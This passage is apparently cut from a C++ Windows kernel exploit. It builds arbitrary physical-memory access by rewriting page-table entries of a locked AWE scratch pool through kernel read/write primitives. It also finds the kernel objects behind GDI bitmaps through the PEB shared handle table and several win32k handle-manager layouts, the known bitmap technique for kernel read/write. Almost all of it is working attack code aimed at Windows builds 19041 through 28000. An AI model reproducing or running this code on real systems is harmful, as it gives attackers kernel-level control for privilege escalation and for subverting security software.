        scratch_pte_cache_ = static_cast<uint64_t*>(VirtualAlloc(
            nullptr, static_cast<SIZE_T>(scratch_page_count) * sizeof(uint64_t),
            MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
        scratch_pfns_ = static_cast<ULONG_PTR*>(VirtualAlloc(
            nullptr, static_cast<SIZE_T>(scratch_page_count) *
                sizeof(ULONG_PTR),
            MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE));
        if (!scratch_pte_cache_ || !scratch_pfns_) {
            scratch_error_stage_ = 23;
            scratch_error_ = ERROR_NOT_ENOUGH_MEMORY;
            return false;
        }

        if (!WEC::acquire_lock_memory_privilege()) {
            scratch_error_stage_ = 24;
            scratch_error_ = GetLastError();
            return false;
        }

        ULONG_PTR pages = scratch_page_count;
        const bool allocated = AllocateUserPhysicalPages(
            GetCurrentProcess(), &pages, scratch_pfns_) != FALSE;
        scratch_pfn_count_ = allocated ? pages : 0;
        if (allocated && pages == scratch_page_count) {
            scratch_pool_ = VirtualAlloc(nullptr, bytes,
                MEM_RESERVE | MEM_PHYSICAL, PAGE_READWRITE);
            if (scratch_pool_ &&
                MapUserPhysicalPages(scratch_pool_, pages, scratch_pfns_))
                scratch_awe_mapped_ = true;
        }

        const DWORD allocation_error = allocated &&
            pages == scratch_page_count ? ERROR_SUCCESS : GetLastError();
        const DWORD mapping_error = scratch_awe_mapped_ ? ERROR_SUCCESS :
            GetLastError();
        if (!scratch_awe_mapped_) {
            if (scratch_pool_) {
                VirtualFree(scratch_pool_, 0, MEM_RELEASE);
                scratch_pool_ = nullptr;
            }
            if (scratch_pfn_count_) {
                ULONG_PTR allocated_pages = scratch_pfn_count_;
                FreeUserPhysicalPages(GetCurrentProcess(), &allocated_pages,
                                      scratch_pfns_);
                scratch_pfn_count_ = 0;
            }
        }
        WEC::release_lock_memory_privilege();

        if (!allocated || pages != scratch_page_count) {
            scratch_error_stage_ = 25;
            scratch_error_ = allocation_error ? allocation_error :
                ERROR_NOT_ENOUGH_MEMORY;
            return false;
        }
        if (!scratch_awe_mapped_) {
            scratch_error_stage_ = 26;
            scratch_error_ = mapping_error;
            return false;
        }
        if ((reinterpret_cast<uintptr_t>(scratch_pool_) & 0xFFFFu) != 0) {
            scratch_error_stage_ = 27;
            scratch_error_ = ERROR_INVALID_ADDRESS;
            return false;
        }

        scratch_pte_base_ = pte_base_ +
            ((reinterpret_cast<uint64_t>(scratch_pool_) >> 12) &
             0xFFFFFFFFFull) * 8;
        if (!refresh_scratch_pte_cache()) return false;
        for (auto& binding : scratch_bindings_) binding = {};
        scratch_use_clock_ = 0;
        scratch_active_ = false;
        scratch_ever_mapped_ = false;
        scratch_shutdown_.store(false, std::memory_order_release);
        scratch_gate_.clear(std::memory_order_release);
        scratch_poisoned_ = false;
        scratch_error_stage_ = 0;
        scratch_error_ = 0;
        return true;
    }

    bool verify_and_repair_scratch_ptes() noexcept {
        if (!scratch_pool_ || !scratch_pte_cache_ || !scratch_pte_base_ ||
            scratch_active_)
            return false;
        constexpr uint32_t batch = static_cast<uint32_t>(worker_bytes / 8);
        uint64_t current[batch]{};
        for (uint32_t i = 0; i < scratch_page_count; i += batch) {
            const uint32_t remaining = scratch_page_count - i;
            const uint32_t count = remaining < batch ? remaining : batch;
            const size_t bytes = static_cast<size_t>(count) * sizeof(uint64_t);
            const uint64_t address = scratch_pte_base_ +
                static_cast<uint64_t>(i) * 8;
            if (!kread(address, current, bytes)) {
                scratch_error_stage_ = 16;
                scratch_error_ = GetLastError();
                scratch_poisoned_ = true;
                return false;
            }
            bool repaired = false;
            for (uint32_t j = 0; j < count; ++j) {
                if (current[j] == scratch_pte_cache_[i + j]) continue;
                const uint64_t pte_address = address +
                    static_cast<uint64_t>(j) * 8;
                if (!kwrite(pte_address, scratch_pte_cache_ + i + j,
                            sizeof(uint64_t))) {
                    scratch_error_stage_ = 17;
                    scratch_error_ = i + j;
                    scratch_poisoned_ = true;
                    return false;
                }
                repaired = true;
            }
            if (repaired) {
                MemoryBarrier();
                if (!kread(address, current, bytes) ||
                    memcmp(current, scratch_pte_cache_ + i, bytes) != 0) {
                    scratch_error_stage_ = 18;
                    scratch_error_ = i;
                    scratch_poisoned_ = true;
                    return false;
                }
            }
        }
        return true;
    }

    bool flush_scratch_translations() noexcept {
        if (!verify_and_repair_scratch_ptes()) return false;
        if (!scratch_awe_mapped_ || !scratch_pfns_ ||
            scratch_pfn_count_ != scratch_page_count) {
            scratch_error_stage_ = 19;
            scratch_error_ = ERROR_INVALID_STATE;
            scratch_poisoned_ = true;
            return false;
        }
        if (!MapUserPhysicalPages(scratch_pool_, scratch_pfn_count_, nullptr)) {
            scratch_error_stage_ = 20;
            scratch_error_ = GetLastError();
            scratch_poisoned_ = true;
            return false;
        }
        scratch_awe_mapped_ = false;
        if (!MapUserPhysicalPages(scratch_pool_, scratch_pfn_count_,
                                  scratch_pfns_)) {
            scratch_error_stage_ = 21;
            scratch_error_ = GetLastError();
            scratch_poisoned_ = true;
            return false;
        }
        scratch_awe_mapped_ = true;
        MemoryBarrier();
        if (!refresh_scratch_pte_cache()) {
            if (!scratch_error_stage_) scratch_error_stage_ = 22;
            scratch_error_ = GetLastError();
            scratch_poisoned_ = true;
            return false;
        }
        for (auto& binding : scratch_bindings_) binding = {};
        return true;
    }

    bool reset_scratch_slot(uint32_t index) noexcept {
        if (!scratch_pool_ || !scratch_pfns_ ||
            index >= scratch_page_count || scratch_active_)
            return false;
        auto* address = static_cast<uint8_t*>(scratch_pool_) +
            static_cast<size_t>(index) * 0x1000;
        if (!MapUserPhysicalPages(address, 1, nullptr)) {
            scratch_error_stage_ = 28;
            scratch_error_ = GetLastError();
            scratch_poisoned_ = true;
            return false;
        }
        if (!MapUserPhysicalPages(address, 1, scratch_pfns_ + index)) {
            scratch_error_stage_ = 29;
            scratch_error_ = GetLastError();
            scratch_poisoned_ = true;
            scratch_awe_mapped_ = false;
            return false;
        }
        const uint64_t pte_address = scratch_pte_base_ +
            static_cast<uint64_t>(index) * 8;
        uint64_t original = 0;
        if (!kread(pte_address, &original, sizeof(original)) ||
            (original & 0x7ull) != 0x7ull ||
            ((original & 0x000FFFFFFFFFF000ull) >> 12) !=
                scratch_pfns_[index]) {
            scratch_error_stage_ = 30;
            scratch_error_ = index;
            scratch_poisoned_ = true;
            return false;
        }
        scratch_pte_cache_[index] = original;
        scratch_bindings_[index] = {};
        return true;
    }

    bool restore_scratch_pte(uint32_t index) noexcept {
        if (!scratch_pte_cache_ || index >= scratch_page_count) return false;
        const uint64_t pte_address = scratch_pte_base_ +
            static_cast<uint64_t>(index) * 8;
        const uint64_t expected = scratch_pte_cache_[index];
        uint64_t observed = 0;
        for (uint32_t attempt = 0; attempt < 64; ++attempt) {
            if (kwrite(pte_address, &expected, sizeof(expected))) {
                MemoryBarrier();
                if (primitive_read_current(&observed, sizeof(observed)) &&
                    observed == expected) {
                    scratch_active_ = false;
                    return true;
                }
            }
            YieldProcessor();
        }
        scratch_error_stage_ = 22;
        scratch_error_ = index;
        scratch_poisoned_ = true;
        return false;
    }

    bool acquire_scratch_gate() noexcept {
        if (scratch_shutdown_.load(std::memory_order_acquire)) return false;
        while (scratch_gate_.test_and_set(std::memory_order_acquire)) {
            if (scratch_shutdown_.load(std::memory_order_acquire))
                return false;
            YieldProcessor();
        }
        if (scratch_shutdown_.load(std::memory_order_acquire)) {
            scratch_gate_.clear(std::memory_order_release);
            return false;
        }
        return true;
    }

    void release_scratch_gate() noexcept {
        scratch_gate_.clear(std::memory_order_release);
    }

    bool map_scratch(uint64_t physical, uint64_t& alias) noexcept {
        alias = 0;
        constexpr uint64_t pfn_mask = 0x000FFFFFFFFFF000ull;
        if (!(physical & pfn_mask) ||
            (physical & ~0x000FFFFFFFFFFFFFull) ||
            !acquire_scratch_gate())
            return false;
        if (!scratch_pool_ || !scratch_pte_cache_ || scratch_active_ ||
            scratch_poisoned_) {
            release_scratch_gate();
            return false;
        }
        const uint64_t target_pfn = (physical & pfn_mask) >> 12;
        uint32_t index = scratch_page_count;
        uint32_t empty = scratch_page_count;
        uint32_t oldest = 0;
        uint64_t oldest_use = ~0ull;
        for (uint32_t i = 0; i < scratch_page_count; ++i) {
            const auto& binding = scratch_bindings_[i];
            if (binding.target_pfn == target_pfn) {
                index = i;
                break;
            }
            if (!binding.target_pfn && empty == scratch_page_count)
                empty = i;
            if (binding.last_use < oldest_use) {
                oldest_use = binding.last_use;
                oldest = i;
            }
        }
        if (index == scratch_page_count) {
            index = empty != scratch_page_count ? empty : oldest;
            if (scratch_bindings_[index].target_pfn &&
                !reset_scratch_slot(index)) {
                release_scratch_gate();
                return false;
            }
            scratch_bindings_[index].target_pfn = target_pfn;
        }
        if (++scratch_use_clock_ == 0) scratch_use_clock_ = 1;
        scratch_bindings_[index].last_use = scratch_use_clock_;
        const uint64_t pte_address = scratch_pte_base_ +
            static_cast<uint64_t>(index) * 8;
        const uint64_t pte = (scratch_pte_cache_[index] & ~pfn_mask) |
            (physical & pfn_mask);
        scratch_active_ = true;
        scratch_active_index_ = index;
        scratch_ever_mapped_ = true;
        if (!kwrite(pte_address, &pte, sizeof(pte))) {
            restore_scratch_pte(index);
            release_scratch_gate();
            return false;
        }
        MemoryBarrier();
        uint64_t observed = 0;
        if (!primitive_read_current(&observed, sizeof(observed)) ||
            observed != pte) {
            restore_scratch_pte(index);
            release_scratch_gate();
            return false;
        }
        alias = reinterpret_cast<uint64_t>(scratch_pool_) +
            static_cast<uint64_t>(index) * 0x1000 + (physical & 0xFFF);
        return true;
    }

    bool unmap_scratch() noexcept {
        if (!scratch_active_) return true;
        const bool restored = restore_scratch_pte(scratch_active_index_);
        release_scratch_gate();
        return restored;
    }

    bool restore_active_scratch() noexcept {
        if (!scratch_active_) return true;
        return restore_scratch_pte(scratch_active_index_);
    }

    bool fail(uint32_t stage, uint32_t error = 0) noexcept {
        init_error_stage_ = stage;
        init_error_ = error;
        diagnostics_.stage = stage;
        diagnostics_.win32_error = error;
        destroy();
        return false;
    }

    bool validate_surface(WEC& memory, uint64_t surface,
                          uint32_t expected_bytes, uint64_t dtb,
                          const char* debug_tag = nullptr) const noexcept {
        if (!detail::canonical_kernel(surface)) {
            if (debug_tag)
                printf("[wec-bitmap] %s invalid-surface=%016llX "
                       "expected=%u dtb=%016llX\n",
                    debug_tag, static_cast<unsigned long long>(surface),
                    expected_bytes, static_cast<unsigned long long>(dtb));
            return false;
        }
        uint8_t object[0x80]{};
        if (!detail::read_wec(memory, surface, object, sizeof(object), dtb)) {
            if (debug_tag)
                printf("[wec-bitmap] %s surface-read-failed=%016llX "
                       "dtb=%016llX\n",
                    debug_tag, static_cast<unsigned long long>(surface),
                    static_cast<unsigned long long>(dtb));
            return false;
        }
        uint32_t flags = 0, bits = 0;
        uint64_t scan0 = 0;
        memcpy(&flags, object + layout_.flags, sizeof(flags));
        memcpy(&bits, object + layout_.surfobj + 0x28, sizeof(bits));
        memcpy(&scan0, object + layout_.pv_scan0, sizeof(scan0));
        const bool ok = (flags & layout_.api_bitmap) &&
            bits == expected_bytes && detail::canonical_kernel(scan0);
        if (debug_tag)
            printf("[wec-bitmap] %s surface=%016llX flags=%08X "
                   "api-mask=%08X bits=%u expected=%u scan0=%016llX ok=%u\n",
                debug_tag, static_cast<unsigned long long>(surface), flags,
                layout_.api_bitmap, bits, expected_bytes,
                static_cast<unsigned long long>(scan0), ok ? 1u : 0u);
        return ok;
    }

    uint64_t resolve_legacy_manager(WEC& memory, uint64_t manager,
                                    HBITMAP bitmap,
                                    uint64_t dtb) const noexcept {
        if (!detail::canonical_kernel(manager)) return 0;
        const uint32_t index = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(bitmap)) & 0xFFFFu;
        const uint64_t level0 = detail::read64_wec(
            memory, manager + 0x10, dtb);
        const uint64_t sub = detail::read64_wec(
            memory, level0 + 0x08, dtb);
        const uint64_t lookup = detail::read64_wec(
            memory, sub + 0x18, dtb);
        const uint64_t buckets = detail::read64_wec(
            memory, lookup, dtb);
        const uint64_t bucket = detail::read64_wec(
            memory, buckets + static_cast<uint64_t>(index >> 8) * 8,
            dtb);
        return detail::read64_wec(
            memory, bucket + static_cast<uint64_t>(index & 0xFF) * 16 + 8,
            dtb);
    }

    uint64_t resolve_v2_manager(WEC& memory, uint64_t manager,
                                HBITMAP bitmap,
                                uint64_t dtb) const noexcept {
        if (!detail::canonical_kernel(manager)) return 0;
        const uint32_t index = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(bitmap)) & 0xFFFFu;
        const uint64_t root = detail::read64_wec(
            memory, manager + 0x08, dtb);
        const uint64_t descriptor_array = detail::read64_wec(
            memory, root, dtb);
        const uint64_t descriptor = detail::read64_wec(
            memory, descriptor_array, dtb);
        const uint64_t lookup = detail::read64_wec(
            memory, descriptor, dtb);
        const uint64_t buckets = detail::read64_wec(
            memory, lookup, dtb);
        const uint64_t bucket = detail::read64_wec(
            memory, buckets + static_cast<uint64_t>(index >> 8) * 8,
            dtb);
        return detail::read64_wec(
            memory, bucket + static_cast<uint64_t>(index & 0xFF) * 16 + 8,
            dtb);
    }

    bool resolve_segmented_manager_segment(WEC& memory, uint64_t manager,
                                           uint32_t index, uint64_t dtb,
                                           uint64_t& segment,
                                           uint32_t& local_index) const noexcept {
        segment = 0;
        local_index = 0;
        if (!detail::canonical_kernel(manager)) return false;

        const uint64_t directory = detail::read64_wec(
            memory, manager + 0x10, dtb);
        if (!detail::canonical_kernel(directory)) return false;

        uint16_t extension_count = 0;
        uint32_t extension_base = 0;
        if (!detail::read_wec(memory, directory + 0x02,
                &extension_count, sizeof(extension_count), dtb) ||
            !detail::read_wec(memory, directory + 0x808,
                &extension_base, sizeof(extension_base), dtb))
            return false;

        // HmgShareLockCheck performs these operations in EAX. The add wraps,
        // so this is (extension_count - 1) segments, not a 64-bit addition of
        // 0xFFFF segments.
        const uint32_t extension_span =
            (static_cast<uint32_t>(extension_count) + 0xFFFFu) << 16;
        const uint32_t limit = extension_base + extension_span;
        if (index >= limit) return false;

        if (index < extension_base) {
            segment = detail::read64_wec(memory, directory + 0x08, dtb);
            local_index = index;
        } else {
            const uint32_t extension = (index - extension_base) >> 16;
            segment = detail::read64_wec(
                memory, directory + 0x10 + static_cast<uint64_t>(extension) * 8,
                dtb);
            local_index = index - extension_base - extension * 0x10000u;
        }
        if (!detail::canonical_kernel(segment)) return false;

        uint32_t count = 0;
        return detail::read_wec(memory, segment + 0x14,
                   &count, sizeof(count), dtb) &&
            local_index < count;
    }

    uint32_t normalize_segmented_manager_index(WEC& memory, uint64_t manager,
                                               uint32_t index,
                                               uint64_t dtb) const noexcept {
        uint32_t manager_count = 0;
        if (!detail::read_wec(memory, manager, &manager_count,
                sizeof(manager_count), dtb))
            return index;

        if (index >= 0x10000u) {
            const uint32_t low_index = index & 0xFFFFu;
            if (manager_count <= 0x10000u) {
                index = low_index;
            } else {
                uint64_t entry_segment = 0;
                uint32_t entry_index = 0;
                if (resolve_segmented_manager_segment(
                        memory, manager, low_index, dtb,
                        entry_segment, entry_index)) {
                    const uint64_t entries = detail::read64_wec(
                        memory, entry_segment, dtb);
                    uint8_t unique = 0;
                    if (detail::canonical_kernel(entries) &&
                        detail::read_wec(memory,
                            entries + static_cast<uint64_t>(entry_index) * 24 +
                                13,
                            &unique, sizeof(unique), dtb) &&
                        unique == static_cast<uint8_t>(index >> 16))
                        index = low_index;
                }
            }
        }
        return index;
    }

    uint64_t resolve_segmented_manager_entry(WEC& memory, uint64_t manager,
                                             uint32_t index,
                                             uint64_t dtb) const noexcept {
        uint64_t segment = 0;
        uint32_t local_index = 0;
        if (!resolve_segmented_manager_segment(
                memory, manager, index, dtb, segment, local_index))
            return 0;
        const uint64_t entries = detail::read64_wec(memory, segment, dtb);
        if (!detail::canonical_kernel(entries)) return 0;
        return entries + static_cast<uint64_t>(local_index) * 24;
    }

    uint64_t resolve_segmented_manager_object(WEC& memory, uint64_t manager,
                                              uint32_t index,
                                              uint64_t dtb) const noexcept {
        index = normalize_segmented_manager_index(
            memory, manager, index, dtb);

        uint64_t segment = 0;
        uint32_t local_index = 0;
        if (!resolve_segmented_manager_segment(
                memory, manager, index, dtb, segment, local_index))
            return 0;

        const uint64_t bucket_owner = detail::read64_wec(
            memory, segment + 0x18, dtb);
        const uint64_t bucket_directory = detail::read64_wec(
            memory, bucket_owner, dtb);
        const uint64_t bucket = detail::read64_wec(
            memory, bucket_directory +
                static_cast<uint64_t>(local_index >> 8) * 8,
            dtb);
        if (!detail::canonical_kernel(bucket)) return 0;
        return detail::read64_wec(memory,
            bucket + static_cast<uint64_t>(local_index & 0xFFu) * 16 + 8,
            dtb);
    }

    uint64_t resolve_segmented_manager(WEC& memory, uint64_t manager,
                                       HBITMAP bitmap,
                                       uint64_t dtb) const noexcept {
        if (!detail::canonical_kernel(manager) || !bitmap) return 0;

        const uint32_t raw_handle = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(bitmap));
        uint32_t public_index = (raw_handle & 0xFFFFu) |
            ((raw_handle >> 8) & 0x00FF0000u);
        public_index = normalize_segmented_manager_index(
            memory, manager, public_index, dtb);

        // HANDLELOCK::vLockHandle resolves the public handle to its 24-byte
        // entry. HmgShareLockCheck then validates bitmap type 5 and the public
        // uniqueness value before resolving the internal handle in entry[0].
        const uint64_t entry = resolve_segmented_manager_entry(
            memory, manager, public_index, dtb);
        if (!detail::canonical_kernel(entry)) return 0;
        uint32_t internal_index = 0;
        uint16_t uniqueness = 0;
        uint8_t type = 0;
        if (!detail::read_wec(memory, entry,
                &internal_index, sizeof(internal_index), dtb) ||
            !detail::read_wec(memory, entry + 0x0C,
                &uniqueness, sizeof(uniqueness), dtb) ||
            !detail::read_wec(memory, entry + 0x0E,
                &type, sizeof(type), dtb) ||
            type != 5 || uniqueness != static_cast<uint16_t>(raw_handle >> 16))
            return 0;

        return resolve_segmented_manager_object(
            memory, manager, internal_index, dtb);
    }

    bool resolve_cxx_manager_segment(WEC& memory, uint64_t manager,
                                     uint32_t index, uint64_t dtb,
                                     uint64_t& segment,
                                     uint32_t& local_index) const noexcept {
        segment = 0;
        local_index = 0;
        if (!detail::canonical_kernel(manager)) return false;

        const uint64_t directory = detail::read64_wec(
            memory, manager + 0x08, dtb);
        if (!detail::canonical_kernel(directory)) return false;

        uint16_t segment_count = 0;
        uint32_t extension_base = 0;
        if (!detail::read_wec(memory, directory + 0x0C,
                &segment_count, sizeof(segment_count), dtb) ||
            !detail::read_wec(memory, directory + 0x08,
                &extension_base, sizeof(extension_base), dtb) ||
            !segment_count)
            return false;

        const uint32_t extension_span =
            (static_cast<uint32_t>(segment_count) - 1u) << 16;
        const uint32_t limit = extension_base + extension_span;
        if (index >= limit) return false;

        uint32_t segment_index = 0;
        if (index < extension_base) {
            local_index = index;
        } else {
            segment_index = ((index - extension_base) >> 16) + 1u;
            if (segment_index >= segment_count) return false;
            local_index = index - extension_base -
                (segment_index - 1u) * 0x10000u;
        }

        const uint64_t segments = detail::read64_wec(
            memory, directory, dtb);
        if (!detail::canonical_kernel(segments)) return false;
        segment = detail::read64_wec(memory,
            segments + static_cast<uint64_t>(segment_index) * 8, dtb);
        if (!detail::canonical_kernel(segment)) return false;

        uint32_t count = 0;
        return detail::read_wec(memory, segment + 0x10,
                   &count, sizeof(count), dtb) &&
            local_index < count;
    }

    uint64_t resolve_cxx_manager_entry(WEC& memory, uint64_t manager,
                                       uint32_t index,
                                       uint64_t dtb) const noexcept {
        uint64_t segment = 0;
        uint32_t local_index = 0;
        if (!resolve_cxx_manager_segment(
                memory, manager, index, dtb, segment, local_index))
            return 0;
        const uint64_t entries = detail::read64_wec(
            memory, segment + 0x08, dtb);
        if (!detail::canonical_kernel(entries)) return 0;
        return entries + static_cast<uint64_t>(local_index) * 24;
    }

    uint32_t normalize_cxx_manager_index(WEC& memory, uint64_t manager,
                                         uint32_t index,
                                         uint64_t dtb) const noexcept {
        uint32_t manager_count = 0;
        if (!detail::read_wec(memory, manager + 0x10, &manager_count,
                sizeof(manager_count), dtb))
            return index;

        if (index >= 0x10000u) {
            const uint32_t low_index = index & 0xFFFFu;
            if (manager_count <= 0x10000u) {
                index = low_index;
            } else {
                const uint64_t entry = resolve_cxx_manager_entry(
                    memory, manager, low_index, dtb);
                uint8_t unique = 0;
                if (detail::canonical_kernel(entry) &&
                    detail::read_wec(memory, entry + 0x0D,
                        &unique, sizeof(unique), dtb) &&
                    unique == static_cast<uint8_t>(index >> 16))
                    index = low_index;
            }
        }
        return index;
    }

    uint64_t resolve_cxx_manager_object(WEC& memory, uint64_t manager,
                                        uint32_t index,
                                        uint64_t dtb) const noexcept {
        index = normalize_cxx_manager_index(memory, manager, index, dtb);

        uint64_t segment = 0;
        uint32_t local_index = 0;
        if (!resolve_cxx_manager_segment(
                memory, manager, index, dtb, segment, local_index))
            return 0;

        const uint64_t bucket_owner = detail::read64_wec(
            memory, segment, dtb);
        const uint64_t bucket_directory = detail::read64_wec(
            memory, bucket_owner, dtb);
        const uint64_t bucket = detail::read64_wec(memory,
            bucket_directory + static_cast<uint64_t>(local_index >> 8) * 8,
            dtb);
        if (!detail::canonical_kernel(bucket)) return 0;
        return detail::read64_wec(memory,
            bucket + static_cast<uint64_t>(local_index & 0xFFu) * 16 + 8,
            dtb);
    }

    uint64_t resolve_cxx_manager(WEC& memory, uint64_t manager,
                                 HBITMAP bitmap,
                                 uint64_t dtb) const noexcept {
        if (!detail::canonical_kernel(manager) || !bitmap) return 0;

        const uint32_t raw_handle = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(bitmap));
        uint32_t public_index = (raw_handle & 0xFFFFu) |
            ((raw_handle >> 8) & 0x00FF0000u);
        public_index = normalize_cxx_manager_index(
            memory, manager, public_index, dtb);

        const uint64_t entry = resolve_cxx_manager_entry(
            memory, manager, public_index, dtb);
        if (!detail::canonical_kernel(entry)) return 0;
        uint32_t internal_index = 0;
        uint16_t uniqueness = 0;
        uint8_t type = 0;
        if (!detail::read_wec(memory, entry,
                &internal_index, sizeof(internal_index), dtb) ||
            !detail::read_wec(memory, entry + 0x0C,
                &uniqueness, sizeof(uniqueness), dtb) ||
            !detail::read_wec(memory, entry + 0x0E,
                &type, sizeof(type), dtb) ||
            type != 5 || uniqueness != static_cast<uint16_t>(raw_handle >> 16))
            return 0;

        return resolve_cxx_manager_object(
            memory, manager, internal_index, dtb);
    }

    bool accept_manager_surfaces(WEC& memory, uint64_t first,
                                 uint64_t second,
                                 uint64_t dtb) noexcept {
        if (!validate_surface(memory, first, 8, dtb) ||
            !validate_surface(memory, second, 256, dtb) || first == second)
            return false;
        manager_surface_ = first;
        worker_surface_ = second;
        surface_dtb_ = dtb;
        ++diagnostics_.manager_matches;
        diagnostics_.address_space = dtb == memory.dtb ? 1u : 2u;
        return true;
    }

    bool try_manager(WEC& memory, uint64_t manager, uint64_t dtb) noexcept {
        ++diagnostics_.manager_checks;

        // Select by proved structure, not by the reported OS build. Enablement
        // releases can retain an older win32k component branch. Trying each
        // reader is safe because no route is accepted until both independently
        // created sentinel SURFACEs pass all invariants.
        const uint64_t cxx_first = resolve_cxx_manager(
            memory, manager, h_manager_, dtb);
        const uint64_t cxx_second = resolve_cxx_manager(
            memory, manager, h_worker_, dtb);
        if (accept_manager_surfaces(memory, cxx_first, cxx_second, dtb))
            return true;

        const uint64_t segmented_first = resolve_segmented_manager(
            memory, manager, h_manager_, dtb);
        const uint64_t segmented_second = resolve_segmented_manager(
            memory, manager, h_worker_, dtb);
        if (accept_manager_surfaces(
                memory, segmented_first, segmented_second, dtb))
            return true;

        const uint64_t legacy_first = resolve_legacy_manager(
            memory, manager, h_manager_, dtb);
        const uint64_t legacy_second = resolve_legacy_manager(
            memory, manager, h_worker_, dtb);
        if (accept_manager_surfaces(
                memory, legacy_first, legacy_second, dtb))
            return true;

        const uint64_t v2_first = resolve_v2_manager(
            memory, manager, h_manager_, dtb);
        const uint64_t v2_second = resolve_v2_manager(
            memory, manager, h_worker_, dtb);
        if (accept_manager_surfaces(memory, v2_first, v2_second, dtb))
            return true;

        ++diagnostics_.validation_failures;
        return false;
    }

    bool resolve_win10_shared_handle_table(WEC& memory) noexcept {
        // Win10 x64 exposes the process GDI handle cells through
        // PEB.GdiSharedHandleTable. A cell is 0x18 bytes and begins with the
        // kernel object address. Validation below proves that both selected
        // objects are the expected bitmap SURFACEs before either is written.
        auto* peb = reinterpret_cast<const uint8_t*>(
            NtCurrentTeb()->ProcessEnvironmentBlock);
        if (!peb) {
            printf("[wec-bitmap] win10 PEB unavailable\n");
            return false;
        }
        const uint64_t table = *reinterpret_cast<const uint64_t*>(peb + 0xF8);
        if (table < 0x10000 || table >= 0x00007FFFFFFEFFFFull) {
            printf("[wec-bitmap] win10 invalid GdiSharedHandleTable "
                   "peb=%p table=%016llX\n", peb,
                   static_cast<unsigned long long>(table));
            return false;
        }

        constexpr uint64_t cell_size = 0x18;
        const uint32_t manager_index = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(h_manager_)) & 0xFFFFu;
        const uint32_t worker_index = static_cast<uint32_t>(
            reinterpret_cast<uintptr_t>(h_worker_)) & 0xFFFFu;
        const uint64_t first = *reinterpret_cast<const uint64_t*>(
            table + static_cast<uint64_t>(manager_index) * cell_size);
        const uint64_t second = *reinterpret_cast<const uint64_t*>(
            table + static_cast<uint64_t>(worker_index) * cell_size);
        printf("[wec-bitmap] win10 build=%u peb=%p table=%016llX "
               "manager-h=%p index=%u object=%016llX "
               "worker-h=%p index=%u object=%016llX\n",
            build_, peb, static_cast<unsigned long long>(table),
            h_manager_, manager_index, static_cast<unsigned long long>(first),
            h_worker_, worker_index, static_cast<unsigned long long>(second));
        const uint64_t address_spaces[] = {memory.dtb, memory.system_dtb};
        for (unsigned address_space = 0; address_space < 2;
             ++address_space) {
            const uint64_t dtb = address_spaces[address_space];
            if (!dtb || (address_space == 1 &&
                         dtb == address_spaces[0]))
                continue;
            const bool first_ok = validate_surface(
                memory, first, 8, dtb, "win10-manager-cell");
            const bool second_ok = validate_surface(
                memory, second, 256, dtb, "win10-worker-cell");
            if (first_ok && second_ok && first != second) {
                manager_surface_ = first;
                worker_surface_ = second;
                surface_dtb_ = dtb;
                return true;
            }
        }
        return false;
    }

    bool scan_session_globals(WEC& memory, uint64_t globals,
                              uint64_t dtb) noexcept {
        if (!detail::canonical_kernel(globals)) return false;
        ++diagnostics_.globals_checked;
        std::array<uint64_t, 0x4000 / 8> words{};
        if (!detail::read_wec(memory, globals, words.data(), sizeof(words),
                              dtb))
            return false;
        for (uint64_t candidate : words) {
            if (detail::canonical_kernel(candidate)) {
                ++diagnostics_.candidates_checked;
                if (try_manager(memory, candidate, dtb)) return true;
            }
        }
        return false;
    }

    bool resolve_surfaces(WEC& memory) noexcept {
        // The verified SURFACE/SURFOBJ fields are unchanged in every sampled
        // Winbindex build from 19041 through 28000. Every accepted object is
        // validated against both bitmap sizes before any write occurs.
        if (build_ <= 22000) {
            if (resolve_win10_shared_handle_table(memory)) return true;
            detail::LocalImage base(L"win32kbase.sys");
            const uint64_t kernel_base = detail::find_kernel_module(
                memory, "win32kbase.sys");
            if (!base || !kernel_base) {
                printf("[wec-bitmap] win10 win32kbase unavailable "
                       "local=%u kernel=%016llX\n", base ? 1u : 0u,
                    static_cast<unsigned long long>(kernel_base));
                return false;
            }
            const auto globals = detail::legacy_manager_globals(base);
            printf("[wec-bitmap] win10 legacy globals=%zu kernel=%016llX "
                   "process-dtb=%016llX system-dtb=%016llX\n",
                globals.size(), static_cast<unsigned long long>(kernel_base),
                static_cast<unsigned long long>(memory.dtb),
                static_cast<unsigned long long>(memory.system_dtb));
            unsigned logged = 0;
            for (uint64_t global_rva : globals) {
                const uint64_t address_spaces[] = {
                    memory.dtb, memory.system_dtb};
                for (unsigned address_space = 0; address_space < 2;
                     ++address_space) {
                    const uint64_t dtb = address_spaces[address_space];
                    if (!dtb || (address_space == 1 &&
                                 dtb == address_spaces[0]))
                        continue;
                    const uint64_t manager = detail::read64_wec(
                        memory, kernel_base + global_rva, dtb);
                    if (detail::canonical_kernel(manager) && logged < 32) {
                        const uint64_t legacy_first = resolve_legacy_manager(
                            memory, manager, h_manager_, dtb);
                        const uint64_t legacy_second = resolve_legacy_manager(
                            memory, manager, h_worker_, dtb);
                        const uint64_t v2_first = resolve_v2_manager(
                            memory, manager, h_manager_, dtb);
                        const uint64_t v2_second = resolve_v2_manager(
                            memory, manager, h_worker_, dtb);
                        printf("[wec-bitmap] legacy[%u] rva=%08llX "
                               "dtb=%016llX manager=%016llX "
                               "legacy=%016llX/%016llX "
                               "v2=%016llX/%016llX\n",
                            logged,
                            static_cast<unsigned long long>(global_rva),
                            static_cast<unsigned long long>(dtb),
                            static_cast<unsigned long long>(manager),
                            static_cast<unsigned long long>(legacy_first),
                            static_cast<unsigned long long>(legacy_second),
                            static_cast<unsigned long long>(v2_first),
                            static_cast<unsigned long long>(v2_second));
                        ++logged;
                    }
                    if (try_manager(memory, manager, dtb)) return true;
                }
            }
            printf("[wec-bitmap] win10 surface resolution exhausted "
                   "globals=%zu canonical-logged=%u\n",
                globals.size(), logged);
            return false;
        }

        DWORD session_id = 0;
        if (!ProcessIdToSessionId(GetCurrentProcessId(), &session_id)) {
            diagnostics_.detail = 8;
            diagnostics_.win32_error = GetLastError();
            return false;
        }
        diagnostics_.session_id = session_id;
        std::vector<uint64_t> states;
        if (build_ < 26100) {
            states = detail::session_states(memory, L"win32ksgd.sys",
                "SGDGetSessionState", "win32ksgd.sys", session_id,
                &diagnostics_);
        } else {
            states = detail::session_states(memory, L"win32k.sys",
                "W32GetSessionState", "win32k.sys", session_id,
